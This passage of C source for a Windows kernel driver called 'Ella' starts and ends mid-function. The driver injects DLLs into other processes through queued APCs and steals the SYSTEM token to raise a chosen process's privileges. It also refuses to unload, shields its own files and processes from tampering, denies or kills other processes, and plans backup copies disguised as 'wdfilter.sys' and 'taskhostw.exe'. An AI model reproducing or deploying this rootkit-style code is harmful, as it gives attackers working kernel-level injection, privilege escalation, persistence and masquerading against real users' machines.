        if (PathContainsDirectoryComponent(NtName, g_ProtectedDirPrefixes[i])) {
            return TRUE;
        }
    }

    return FALSE;
}

static VOID CaptureProtectedFileIds(VOID) {
    ELLA_FID local[ELLA_MAX_PROTECTED];
    RtlZeroMemory(local, sizeof(local));
    ULONG count = 0;

    BeginInternalFileOp();

    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedCapturePaths) && count < ELLA_MAX_PROTECTED; i++) {
        UNICODE_STRING p;
        RtlInitUnicodeString(&p, g_ProtectedCapturePaths[i]);

        OBJECT_ATTRIBUTES oa;
        InitializeObjectAttributes(&oa, &p, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

        HANDLE h = NULL;
        IO_STATUS_BLOCK iosb = { 0 };
        NTSTATUS st = ZwCreateFile(
            &h,
            FILE_READ_ATTRIBUTES | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,
            FILE_ATTRIBUTE_NORMAL,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            FILE_OPEN,
            FILE_SYNCHRONOUS_IO_NONALERT | FILE_OPEN_REPARSE_POINT,
            NULL,
            0);
        if (!NT_SUCCESS(st)) {
            continue;
        }

        FILE_ID_INFO fidi = { 0 };
        st = ZwQueryInformationFile(h, &iosb, &fidi, sizeof(fidi), FileIdInformation);
        if (NT_SUCCESS(st)) {
            local[count].VolumeSerialNumber = fidi.VolumeSerialNumber;
            local[count].Id = fidi.FileId;
            local[count].Valid = TRUE;
            count++;
        }

        ZwClose(h);
    }

    EndInternalFileOp();

    KIRQL irql;
    KeAcquireSpinLock(&g_ProtectedIdsLock, &irql);
    RtlCopyMemory(g_ProtectedIds, local, sizeof(local));
    g_ProtectedIdCount = count;
    KeReleaseSpinLock(&g_ProtectedIdsLock, irql);

    ELLA_LOG("[Ella] Captured %lu protected file IDs\n", count);
}

static BOOLEAN IsProtectedFileId(PFLT_INSTANCE Instance, PFILE_OBJECT FileObject) {
    if (!Instance || !FileObject) {
        return FALSE;
    }

    FILE_ID_INFO fidi = { 0 };
    NTSTATUS st = FltQueryInformationFile(
        Instance,
        FileObject,
        &fidi,
        sizeof(fidi),
        FileIdInformation,
        NULL);
    if (!NT_SUCCESS(st)) {
        return FALSE;
    }

    BOOLEAN match = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_ProtectedIdsLock, &irql);
    for (ULONG i = 0; i < g_ProtectedIdCount; i++) {
        if (!g_ProtectedIds[i].Valid) {
            continue;
        }
        if (g_ProtectedIds[i].VolumeSerialNumber == fidi.VolumeSerialNumber &&
            RtlCompareMemory(&g_ProtectedIds[i].Id, &fidi.FileId, sizeof(FILE_ID_128)) == sizeof(FILE_ID_128)) {
            match = TRUE;
            break;
        }
    }
    KeReleaseSpinLock(&g_ProtectedIdsLock, irql);

    return match;
}

/* ---------- Pre-create: deny list + hard deny on protected paths ---------- */
static FLT_PREOP_CALLBACK_STATUS EllaPreCreate(
    PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects,
    PVOID* Ctx)
{
    UNREFERENCED_PARAMETER(FltObjects);
    UNREFERENCED_PARAMETER(Ctx);

    if (IsInternalFileOp() || g_ProtectionDisabled) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }
    if (!Data || !Data->Iopb || !Data->Iopb->Parameters.Create.SecurityContext) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    ACCESS_MASK desired = Data->Iopb->Parameters.Create.SecurityContext->DesiredAccess;
    if (!(desired & (ELLA_WRITE_BITS | FILE_EXECUTE))) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    PFLT_FILE_NAME_INFORMATION ni = NULL;
    NTSTATUS st = FltGetFileNameInformation(
        Data,
        FLT_FILE_NAME_NORMALIZED | FLT_FILE_NAME_QUERY_DEFAULT,
        &ni);
    if (!NT_SUCCESS(st) || !ni) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    st = FltParseFileNameInformation(ni);
    if (!NT_SUCCESS(st)) {
        FltReleaseFileNameInformation(ni);
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    if ((desired & FILE_EXECUTE) && IsDeniedImagePath(&ni->Name)) {
        ELLA_LOG("[Ella] PreCreate DENIED image load: %wZ\n", &ni->Name);
        FltReleaseFileNameInformation(ni);
        Data->IoStatus.Status = STATUS_ACCESS_DENIED;
        Data->IoStatus.Information = 0;
        return FLT_PREOP_COMPLETE;
    }

    if (desired & ELLA_WRITE_BITS) {
        BOOLEAN prot = IsProtectedPathName(&ni->Name);
        if (prot) {
            ELLA_LOG("[Ella] PreCreate DENIED write/delete to protected path: %wZ (0x%X)\n",
                &ni->Name, desired);
            FltReleaseFileNameInformation(ni);
            Data->IoStatus.Status = STATUS_ACCESS_DENIED;
            Data->IoStatus.Information = 0;
            return FLT_PREOP_COMPLETE;
        }
    }

    FltReleaseFileNameInformation(ni);
    return FLT_PREOP_SUCCESS_NO_CALLBACK;
}

/* ---------- Post-create: catch anything that slipped through ---------- */
static FLT_POSTOP_CALLBACK_STATUS EllaPostCreate(
    PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects,
    PVOID Ctx,
    FLT_POST_OPERATION_FLAGS Flags)
{
    UNREFERENCED_PARAMETER(Ctx);

    if (IsInternalFileOp() || g_ProtectionDisabled) {
        return FLT_POSTOP_FINISHED_PROCESSING;
    }
    if (FlagOn(Flags, FLTFL_POST_OPERATION_DRAINING)) {
        return FLT_POSTOP_FINISHED_PROCESSING;
    }
    if (!Data || !Data->Iopb || !Data->Iopb->Parameters.Create.SecurityContext) {
        return FLT_POSTOP_FINISHED_PROCESSING;
    }
    if (!NT_SUCCESS(Data->IoStatus.Status)) {
        return FLT_POSTOP_FINISHED_PROCESSING;
    }

    ACCESS_MASK desired = Data->Iopb->Parameters.Create.SecurityContext->DesiredAccess;
    if (!(desired & ELLA_WRITE_BITS)) {
        return FLT_POSTOP_FINISHED_PROCESSING;
    }

    ULONG dispo = (Data->Iopb->Parameters.Create.Options >> 24) & 0xFF;
    if (IsProtectedFileId(FltObjects->Instance, FltObjects->FileObject)) {
        ELLA_LOG("[Ella] PostCreate CANCELLED protected file open (dispo=%lu access=0x%X)\n",
            dispo, desired);
        FltCancelFileOpen(FltObjects->Instance, FltObjects->FileObject);
        Data->IoStatus.Status = STATUS_ACCESS_DENIED;
        Data->IoStatus.Information = 0;
    }

    return FLT_POSTOP_FINISHED_PROCESSING;
}

/* ---------- Pre-set-info: block delete / rename / link ---------- */
static FLT_PREOP_CALLBACK_STATUS EllaPreSetInfo(
    PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects,
    PVOID* Ctx)
{
    UNREFERENCED_PARAMETER(FltObjects);
    UNREFERENCED_PARAMETER(Ctx);

    if (IsInternalFileOp() || g_ProtectionDisabled) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }
    if (!Data || !Data->Iopb) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    FILE_INFORMATION_CLASS cls =
        Data->Iopb->Parameters.SetFileInformation.FileInformationClass;

    if (cls != FileDispositionInformation &&
        cls != FileDispositionInformationEx &&
        cls != FileRenameInformation &&
        cls != FileRenameInformationEx &&
        cls != FileLinkInformation &&
        cls != FileLinkInformationEx) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    PFLT_FILE_NAME_INFORMATION ni = NULL;
    NTSTATUS st = FltGetFileNameInformation(
        Data,
        FLT_FILE_NAME_NORMALIZED | FLT_FILE_NAME_QUERY_DEFAULT,
        &ni);
    if (!NT_SUCCESS(st) || !ni) {
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    st = FltParseFileNameInformation(ni);
    if (!NT_SUCCESS(st)) {
        FltReleaseFileNameInformation(ni);
        return FLT_PREOP_SUCCESS_NO_CALLBACK;
    }

    BOOLEAN prot = IsProtectedPathName(&ni->Name);
    ELLA_LOG("[Ella] PreSetInfo cls=%d path=%wZ prot=%d\n", (int)cls, &ni->Name, prot);
    FltReleaseFileNameInformation(ni);

    if (prot) {
        Data->IoStatus.Status = STATUS_ACCESS_DENIED;
        Data->IoStatus.Information = 0;
        return FLT_PREOP_COMPLETE;
    }

    return FLT_PREOP_SUCCESS_NO_CALLBACK;
}

/* ---------- Instance setup / teardown ---------- */
static NTSTATUS EllaUnload(FLT_FILTER_UNLOAD_FLAGS Fl)
{
    if (!(Fl & FLTFL_FILTER_UNLOAD_MANDATORY)) {
        /* fltmc unload or any other non-mandatory request: refuse. */
        ELLA_LOG("[Ella] Filter unload refused (non-mandatory)\n");
        return STATUS_FLT_DO_NOT_DETACH;
    }

    /* Mandatory unload — system shutdown. Must allow or shutdown hangs. */
    KeSetEvent(&g_ReElevateStop, IO_NO_INCREMENT, FALSE);

    PVOID obHandle = InterlockedExchangePointer(&g_ObProcessHandle, NULL);
    if (obHandle) {
        ObUnRegisterCallbacks(obHandle);
    }

    ELLA_LOG("[Ella] Filter unload (mandatory)\n");
    return STATUS_SUCCESS;
}

static NTSTATUS EllaInstanceSetup(
    PCFLT_RELATED_OBJECTS F,
    FLT_INSTANCE_SETUP_FLAGS Fl,
    DEVICE_TYPE DT,
    FLT_FILESYSTEM_TYPE FS)
{
    UNREFERENCED_PARAMETER(F);
    UNREFERENCED_PARAMETER(Fl);
    UNREFERENCED_PARAMETER(DT);

    if (FS != FLT_FSTYPE_NTFS && FS != FLT_FSTYPE_REFS) {
        ELLA_LOG("[Ella] InstanceSetup: refusing FS=%d\n", (int)FS);
        return STATUS_FLT_DO_NOT_ATTACH;
    }

    ELLA_LOG("[Ella] InstanceSetup: attached FS=%d\n", (int)FS);
    return STATUS_SUCCESS;
}

static const FLT_OPERATION_REGISTRATION EllaOperations[] = {
    { IRP_MJ_CREATE,          0, EllaPreCreate,  EllaPostCreate },
    { IRP_MJ_SET_INFORMATION, 0, EllaPreSetInfo, NULL },
    { IRP_MJ_OPERATION_END }
};

static const FLT_REGISTRATION EllaRegistration = {
    sizeof(FLT_REGISTRATION),
    FLT_REGISTRATION_VERSION,
    FLTFL_REGISTRATION_DO_NOT_SUPPORT_SERVICE_STOP,
    NULL,
    EllaOperations,
    EllaUnload,
    EllaInstanceSetup,
    NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL
};

/* ================================================================== */
/* Thread list walk (no PsGetNextProcessThread — not exported)        */
/* ================================================================== */


/* ================================================================== */
/* APC cleanup — one free per APC, on every path                      */
/* ================================================================== */

/* Delivered path: runs in kernel mode at APC_LEVEL before LoadLibraryW.
   DO NOT free the KAPC here — the kernel still needs it to transition
   to user mode and invoke the normal routine. Freeing it causes a
   use-after-free when the thread returns from the APC. */
static VOID EllaApcKernelRoutine(
    PKAPC Apc,
    PKNORMAL_ROUTINE* NormalRoutine,
    PVOID* NormalContext,
    PVOID* SystemArgument1,
    PVOID* SystemArgument2)
{
    UNREFERENCED_PARAMETER(Apc);
    UNREFERENCED_PARAMETER(NormalRoutine);
    UNREFERENCED_PARAMETER(NormalContext);
    UNREFERENCED_PARAMETER(SystemArgument1);
    UNREFERENCED_PARAMETER(SystemArgument2);
    /* Intentionally empty — the KAPC is leaked here on successful delivery.
       That is the safe trade-off vs. a use-after-free. */
}

/* Thread died with the APC still queued: free without delivery. */
static VOID EllaApcRundownRoutine(PKAPC Apc) {
    ExFreePoolWithTag(Apc, 'cpAE');
}

/* ================================================================== */
/* Kernel injection — APC delivery                                    */
/* ================================================================== */

static NTSTATUS InjectDllKernel(HANDLE Pid, PCWSTR DllPathDos, PBOOLEAN LoadedSuccessfully) {
    if (LoadedSuccessfully) *LoadedSuccessfully = FALSE;
    if (!Pid || Pid == (HANDLE)4 || Pid == PsGetCurrentProcessId())
        return STATUS_INVALID_PARAMETER;

    PEPROCESS target = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &target);
    if (!NT_SUCCESS(st)) return st;

    /* A relative path is resolved against the TARGET's search order, not ours,
       and will fail with ERROR_MOD_NOT_FOUND (126). Reject it up front. */
    if (DllPathDos[0] == L'\0' ||
        !(((DllPathDos[0] >= L'A' && DllPathDos[0] <= L'Z') ||
            (DllPathDos[0] >= L'a' && DllPathDos[0] <= L'z')) &&
            DllPathDos[1] == L':')) {
        DbgPrint("[Ella] Inject: path is not absolute\n");
        ObDereferenceObject(target);
        return STATUS_INVALID_PARAMETER;
    }

    PVOID pLoadLibW = NULL, remotePath = NULL;
    SIZE_T pathBytes = (KWcsLen(DllPathDos) + 1) * sizeof(WCHAR);
    KAPC_STATE apc;

    KeStackAttachProcess(target, &apc);
    __try {
        PVOID k32 = FindModuleAttached(target, L"kernel32.dll");
        if (k32) pLoadLibW = FindExportInModule(k32, "LoadLibraryW");

        if (pLoadLibW) {
            SIZE_T alloc = pathBytes;
            st = ZwAllocateVirtualMemory(ZwCurrentProcess(), &remotePath, 0, &alloc,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (NT_SUCCESS(st)) {
                RtlCopyMemory(remotePath, DllPathDos, pathBytes);
            }
            else {
                pLoadLibW = NULL;
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        pLoadLibW = NULL; remotePath = NULL;
    }
    KeUnstackDetachProcess(&apc);

    if (!pLoadLibW || !remotePath) {
        DbgPrint("[Ella] Inject: LoadLibraryW=0x%p remotePath=0x%p\n",
            pLoadLibW, remotePath);
        ObDereferenceObject(target);
        return STATUS_PROCEDURE_NOT_FOUND;
    }

    ULONG totalThreads = EllaCountThreads(target);
    if (totalThreads == 0) {
        DbgPrint("[Ella] Inject: no threads\n");
        ObDereferenceObject(target);
        return STATUS_NOT_FOUND;
    }

    ULONG queuedCount = 0;

    for (ULONG idx = 1; idx <= totalThreads; idx++) {
        PETHREAD pThread = EllaThreadByIndex(target, idx);
        if (!pThread) continue;

        if (PsGetThreadExitStatus(pThread) != STATUS_PENDING) {
            ObDereferenceObject(pThread);
            continue;
        }

        KAPC* apcObj = (KAPC*)ExAllocatePoolWithTag(NonPagedPool, sizeof(KAPC), 'cpAE');
        if (!apcObj) {
            ObDereferenceObject(pThread);
            continue;
        }

#pragma warning(push)
#pragma warning(disable: 4152)
        KeInitializeApc(apcObj, pThread, OriginalApcEnvironment,
            EllaApcKernelRoutine, EllaApcRundownRoutine,
            (PKNORMAL_ROUTINE)pLoadLibW, UserMode, remotePath);
#pragma warning(pop)

        BOOLEAN inserted = KeInsertQueueApc(apcObj, NULL, NULL, 0);
        ObDereferenceObject(pThread);

        if (inserted) {
            queuedCount++;
            /* Delivered APCs leak one KAPC — see EllaApcKernelRoutine. */
        }
        else {
            ExFreePoolWithTag(apcObj, 'cpAE');
        }
    }

    if (queuedCount == 0) {
        /* No APC was queued, so remotePath is unused — free it. */
        DbgPrint("[Ella] Inject: no APCs queued, freeing remotePath\n");
        KAPC_STATE actx;
        KeStackAttachProcess(target, &actx);
        SIZE_T freeSize = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &remotePath, &freeSize, MEM_RELEASE);
        KeUnstackDetachProcess(&actx);
        ObDereferenceObject(target);
        return STATUS_UNSUCCESSFUL;
    }

    DbgPrint("[Ella] Inject: %lu APCs queued, polling for module\n", queuedCount);

    PCWSTR dllBaseName = DllPathDos;
    for (PCWSTR q = DllPathDos; *q; q++) {
        if (*q == L'\\' || *q == L'/') dllBaseName = q + 1;
    }

    NTSTATUS finalSt = STATUS_DLL_NOT_FOUND;
    for (ULONG i = 0; i < 40; i++) {
        LARGE_INTEGER delay;
        delay.QuadPart = -500000LL;
        KeDelayExecutionThread(KernelMode, FALSE, &delay);

        /* Verification MUST run in the target's address space.
           FindModuleAttached walks the PEB — if we're in the driver's
           context, we walk the driver's PEB, not the target's. */
        BOOLEAN found = FALSE;
        KAPC_STATE vctx;
        KeStackAttachProcess(target, &vctx);
        __try {
            found = (FindModuleAttached(target, dllBaseName) != NULL);
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            found = FALSE;
        }
        KeUnstackDetachProcess(&vctx);

        if (found) {
            finalSt = STATUS_SUCCESS;
            if (LoadedSuccessfully) *LoadedSuccessfully = TRUE;
            ELLA_LOG("[Ella] Inject pid=%p: DLL verified loaded!\n", Pid);
            break;
        }
    }

    if (!NT_SUCCESS(finalSt)) {
        ELLA_LOG("[Ella] Inject pid=%p: %lu APCs queued but DLL NOT found in PEB.\n",
            Pid, queuedCount);
    }

    ObDereferenceObject(target);
    return finalSt;
}




/* ================================================================== */
/* Caller checks                                                       */
/* ================================================================== */
static BOOLEAN CallerIsPopKernel(void) {
    CHAR* n = PsGetProcessImageFileName(PsGetCurrentProcess());
    if (!n || !AnsiStrEqualCI(n, "PopKernEL.exe")) return FALSE;

    PUNICODE_STRING ip = NULL;
    if (!NT_SUCCESS(SeLocateProcessImageName(PsGetCurrentProcess(), &ip)) || !ip)
        return FALSE;

    static const WCHAR suf[] = L"\\ProgramData\\Ella\\PopKernEL.exe";
    UNICODE_STRING s;
    RtlInitUnicodeString(&s, suf);

    BOOLEAN m = FALSE;
    if (ip->Length >= s.Length) {
        UNICODE_STRING t;
        t.Buffer = (PWCH)((PUCHAR)ip->Buffer + ip->Length - s.Length);
        t.Length = s.Length;
        t.MaximumLength = s.Length;
        m = RtlEqualUnicodeString(&t, &s, TRUE);
    }
    ExFreePool(ip);
    return m;
}
static BOOLEAN CallerIsElevated(void) {
    PACCESS_TOKEN tok = PsReferencePrimaryToken(PsGetCurrentProcess());
    if (!tok) return FALSE;
    BOOLEAN a = FALSE; PVOID ev = NULL;
    if (NT_SUCCESS(SeQueryInformationToken(tok, TokenElevation, &ev)) && ev) {
        if (((TOKEN_ELEVATION*)ev)->TokenIsElevated) a = TRUE;
        ExFreePool(ev);
    }
    PsDereferencePrimaryToken(tok);
    return a;
}
static BOOLEAN CallerAllowed(void) {
    return CallerIsPopKernel();
}
static BOOLEAN CallerIsTrusted(void) {
    return (ExGetPreviousMode() == KernelMode) ||
        (g_ProtectedPid && PsGetCurrentProcessId() == g_ProtectedPid);
}

/* ================================================================== */
/* Ob callbacks                                                        */
/* ================================================================== */
static OB_PREOP_CALLBACK_STATUS ObProcessPreCallback(PVOID Ctx, POB_PRE_OPERATION_INFORMATION Info) {
    UNREFERENCED_PARAMETER(Ctx);
    if (g_ProtectionDisabled) return OB_PREOP_SUCCESS;
    if (Info->ObjectType != *PsProcessType) return OB_PREOP_SUCCESS;
    PEPROCESS t = (PEPROCESS)Info->Object;
    if (!IsProtectedTarget(t)) return OB_PREOP_SUCCESS;
    if (Info->KernelHandle) return OB_PREOP_SUCCESS;
    ACCESS_MASK* m = NULL;
    if (Info->Operation == OB_OPERATION_HANDLE_CREATE) m = &Info->Parameters->CreateHandleInformation.DesiredAccess;
    else if (Info->Operation == OB_OPERATION_HANDLE_DUPLICATE) m = &Info->Parameters->DuplicateHandleInformation.DesiredAccess;
    if (m) *m &= ~g_ProcessStripMask;
    return OB_PREOP_SUCCESS;
}
static BOOLEAN EndsWithNtSuffix(PCUNICODE_STRING Full, PCWSTR Suffix) {
    if (!Full || !Full->Buffer) return FALSE;
    UNICODE_STRING s; RtlInitUnicodeString(&s, Suffix);
    if (Full->Length < s.Length) return FALSE;
    UNICODE_STRING t;
    t.Buffer = (PWCH)((PUCHAR)Full->Buffer + Full->Length - s.Length);
    t.Length = s.Length; t.MaximumLength = s.Length;
    return RtlEqualUnicodeString(&t, &s, TRUE);
}


static POBJECT_NAME_INFORMATION QueryObjectNameSafe(PFILE_OBJECT fo) {
    ULONG size = 0x400;
    for (int t = 0; t < 4; t++) {
        POBJECT_NAME_INFORMATION ni = (POBJECT_NAME_INFORMATION)ExAllocatePoolWithTag(NonPagedPool, size, 'enaN');
        if (!ni) return NULL;
        ULONG ret = 0;
        NTSTATUS qs = ObQueryNameString(fo, ni, size, &ret);
        if (NT_SUCCESS(qs)) return ni;
        ExFreePoolWithTag(ni, 'enaN');
        if (qs != STATUS_INFO_LENGTH_MISMATCH || ret <= size) return NULL;
        size = ret + 0x100; if (size > 0x10000) return NULL;
    }
    return NULL;
}
static NTSTATUS RegisterObCallbacks(VOID) {
    OB_OPERATION_REGISTRATION ops[2] = { 0 };
    OB_CALLBACK_REGISTRATION reg = { 0 };
    UNICODE_STRING alt;

    ops[0].ObjectType = PsProcessType;
    ops[0].Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    ops[0].PreOperation = ObProcessPreCallback;

    ops[1].ObjectType = IoFileObjectType;
    ops[1].Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    ops[1].PreOperation = ObFilePreCallback;

    RtlInitUnicodeString(&alt, L"320000");
    reg.Version = FLT_REGISTRATION_VERSION;
    reg.OperationRegistrationCount = 2;
    reg.Altitude = alt;
    reg.OperationRegistration = ops;

    NTSTATUS st = ObRegisterCallbacks(&reg, &g_ObProcessHandle);
    if (!NT_SUCCESS(st)) g_ObProcessHandle = NULL;
    return st;
}

static BOOLEAN PathIsProtectedFile(PCUNICODE_STRING P) {
    return IsProtectedPathName(P);
}

static OB_PREOP_CALLBACK_STATUS ObFilePreCallback(PVOID Ctx, POB_PRE_OPERATION_INFORMATION Info) {
    UNREFERENCED_PARAMETER(Ctx);
    if (g_ProtectionDisabled) return OB_PREOP_SUCCESS;
    if (Info->ObjectType != *IoFileObjectType) return OB_PREOP_SUCCESS;
    if (Info->KernelHandle) return OB_PREOP_SUCCESS;
    PFILE_OBJECT fo = (PFILE_OBJECT)Info->Object;
    if (!fo) return OB_PREOP_SUCCESS;
    POBJECT_NAME_INFORMATION ni = QueryObjectNameSafe(fo);
    if (!ni) return OB_PREOP_SUCCESS;
    ACCESS_MASK* m = NULL;
    if (Info->Operation == OB_OPERATION_HANDLE_CREATE) m = &Info->Parameters->CreateHandleInformation.DesiredAccess;
    else if (Info->Operation == OB_OPERATION_HANDLE_DUPLICATE) m = &Info->Parameters->DuplicateHandleInformation.DesiredAccess;
    if (m && PathIsProtectedFile(&ni->Name)) *m &= ~ELLA_WRITE_BITS;
    ExFreePoolWithTag(ni, 'enaN');
    return OB_PREOP_SUCCESS;
}


/* ================================================================== */
/* Process notify                                                      */
/* ================================================================== */
typedef struct _BOOT_DEFER { HANDLE Pid; BOOT_ENTRY E; } BOOT_DEFER;
static VOID BootDeferWorker(PVOID Ctx) {
    BOOT_DEFER* d = (BOOT_DEFER*)Ctx;
    for (int i = 0; i < 20; i++) {
        SafeDelayMs(100);
        PEPROCESS p = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId(d->Pid, &p))) {
            PPEB peb = PsGetProcessPeb(p);
            ObDereferenceObject(p);
            if (peb) break;
        }
        else {
            ExFreePoolWithTag(d, 'tooB');
            PsTerminateSystemThread(STATUS_SUCCESS);
            return;
        }
    }
    ApplyBootActionsToPid(&d->E, d->Pid);
    ExFreePoolWithTag(d, 'tooB');
    PsTerminateSystemThread(STATUS_SUCCESS);
}
static VOID ProcessNotifyCallbackEx(PEPROCESS P, HANDLE Pid, PPS_CREATE_NOTIFY_INFO Info) {
    UNREFERENCED_PARAMETER(P);
    if (!Info) {
        for (int i = 0; i < MAX_BOOT_ENTRIES; i++) {
            if (g_BootAppliedFlag[i] && g_BootAppliedPid[i] == Pid) {
                g_BootAppliedFlag[i] = FALSE;
                g_BootAppliedPid[i] = NULL;
                g_BootAppliedCt[i] = 0;
            }
        }
        return;
    }
    if (!Info->ImageFileName) return;

    /* ===== PASTE YOUR DENY BLOCK HERE ===== */
    {
        BOOLEAN deny = FALSE;
        KIRQL irql;
        KeAcquireSpinLock(&g_DeniedLock, &irql);
        for (ULONG i = 0; i < g_DeniedCount; i++) {
            if (!g_DeniedPaths[i].Active) continue;
            if (PathEndsWithComponent(Info->ImageFileName, g_DeniedPaths[i].Suffix)) {
                deny = TRUE; break;
            }
        }
        KeReleaseSpinLock(&g_DeniedLock, irql);
        if (deny) {
            ELLA_LOG("[Ella] Refusing creation: %wZ (pid %p)\n", Info->ImageFileName, Pid);
            Info->CreationStatus = STATUS_ACCESS_DENIED;
            return;
        }
    }
    /* ===== END DENY BLOCK ===== */

    if (PathEndsWithComponent(Info->ImageFileName, L"PopKernEL.exe")) {
        ELLA_LOG("[Ella] PopKernEL launch (PID %p) - client handles setup\n", Pid);
        return;
    }
    KIRQL irql;
    KeAcquireSpinLock(&g_BootConfigLock, &irql);
    BOOT_CONFIG snap = g_BootConfig;
    KeReleaseSpinLock(&g_BootConfigLock, irql);
    /* ... rest of the function unchanged ... */
    for (ULONG i = 0; i < snap.Count; i++) {
        if (snap.Entries[i].Name[0] == 0) continue;
        if (PathEndsWithComponent(Info->ImageFileName, snap.Entries[i].Name)) {
            ELLA_LOG("[Ella] Boot preset match: %ws -> %p\n", snap.Entries[i].Name, Pid);
            HANDLE hT = NULL;
            BOOT_DEFER* d = ExAllocatePoolWithTag(NonPagedPool, sizeof(BOOT_DEFER), 'tooB');
            if (d) {
                d->Pid = Pid; d->E = snap.Entries[i];
                if (NT_SUCCESS(PsCreateSystemThread(&hT, THREAD_ALL_ACCESS, NULL, NULL, NULL, BootDeferWorker, d)))
                    ZwClose(hT);
                else ExFreePoolWithTag(d, 'tooB');
            }
            break;
        }
    }
}

/* ================================================================== */
/* Workers                                                             */
/* ================================================================== */
typedef struct _KILL_DEFER { HANDLE Pid; } KILL_DEFER;

static VOID KillDeferWorker(PVOID Ctx) {
    KILL_DEFER* d = (KILL_DEFER*)Ctx;
    NTSTATUS st = KillProcessKernel(d->Pid);
    if (!NT_SUCCESS(st)) {
        /* retry once — process may still be initializing */
        SafeDelayMs(10);
        KillProcessKernel(d->Pid);
    }
    ExFreePoolWithTag(d, 'lliK');
    PsTerminateSystemThread(STATUS_SUCCESS);
}
static VOID BootConfigWorker(PVOID Ctx) {
    UNREFERENCED_PARAMETER(Ctx);
    SafeDelaySeconds(3);
    CaptureProtectedFileIds();
    for (int i = 0; i < 12; i++) { ApplyBootConfigPass(); SafeDelaySeconds(5); }
    for (int i = 0; i < 12; i++) { ApplyBootConfigPass(); SafeDelaySeconds(20); }
    PsTerminateSystemThread(STATUS_SUCCESS);
}
static VOID ReElevateWorker(PVOID Ctx) {
    UNREFERENCED_PARAMETER(Ctx);
    LARGE_INTEGER iv; iv.QuadPart = -10 * 1000 * 1000LL;
    while (1) {
        if (KeWaitForSingleObject(&g_ReElevateStop, Executive, KernelMode, FALSE, &iv) == STATUS_SUCCESS) break;
        KIRQL i; KeAcquireSpinLock(&g_ProtectedLock, &i);
        HANDLE prot = g_ProtectedPid; LONGLONG ect = g_ProtectedCreateTime;
        KeReleaseSpinLock(&g_ProtectedLock, i);
        if (!prot) continue;
        PEPROCESS t = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId(prot, &t))) { SetProtectedTarget(NULL); continue; }
        if (ect && PsGetProcessCreateTimeQuadPart(t) != ect) { ObDereferenceObject(t); SetProtectedTarget(NULL); continue; }
        RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
        BOOLEAN f; ULONG_PTR off = LookupTokenOffset(osv.dwBuildNumber, &f);
        if (f && FindSavedToken(prot)) {
            PEPROCESS sys = PsInitialSystemProcess;
            ULONG_PTR* tP = (ULONG_PTR*)((PUCHAR)t + off);
            ULONG_PTR* sP = (ULONG_PTR*)((PUCHAR)sys + off);
            ULONG_PTR rT = *tP, rS = *sP;
            if (TokenFieldLooksSane(rT) && TokenFieldLooksSane(rS) && (rT & ~0x7ULL) != (rS & ~0x7ULL)) {
                *tP = (rS & ~0x7ULL) | (rT & 0x7ULL);
                ELLA_LOG("[Ella] ReElevate pid=%p: token was reverted, restored\n", prot);
            }
        }
        ObDereferenceObject(t);
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

/* ================================================================== */
/* Self-recovery (merged from auto.c)                                  */
/* ================================================================== */
/* ================================================================== */
/* Self-recovery (standalone worker, independent of minifilter)        */
/* ================================================================== */
static const WCHAR* g_LiveSysPath = L"\\SystemRoot\\System32\\drivers\\Ella.sys";
static const WCHAR* g_LiveExePath = L"\\??\\C:\\ProgramData\\Ella\\PopKernEL.exe";
static const WCHAR* g_BackupSys32 = L"\\SystemRoot\\System32\\win32\\wdfilter.sys";
static const WCHAR* g_BackupSys64 = L"\\SystemRoot\\System32\\win64\\wdfilter.sys";
static const WCHAR* g_BackupExe32 = L"\\SystemRoot\\System32\\win32\\taskhostw.exe";
static const WCHAR* g_BackupExe64 = L"\\SystemRoot\\System32\\win64\\taskhostw.exe";

static VOID BeginInternalFileOp(VOID) {
    g_InternalFileOpTid = (LONG)(ULONG_PTR)PsGetCurrentThreadId();
    InterlockedIncrement(&g_InternalFileOp);
}
static VOID EndInternalFileOp(VOID) {
    InterlockedDecrement(&g_InternalFileOp);
    if (InterlockedCompareExchange(&g_InternalFileOp, 0, 0) == 0)
        g_InternalFileOpTid = 0;
}

static NTSTATUS EnsureDirKernel(PCWSTR Dir) {
    UNICODE_STRING u; RtlInitUnicodeString(&u, Dir);
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &u, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL; IO_STATUS_BLOCK iosb = { 0 };
    NTSTATUS st = ZwCreateFile(&h, FILE_LIST_DIRECTORY | SYNCHRONIZE, &oa, &iosb,
        NULL, FILE_ATTRIBUTE_DIRECTORY,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
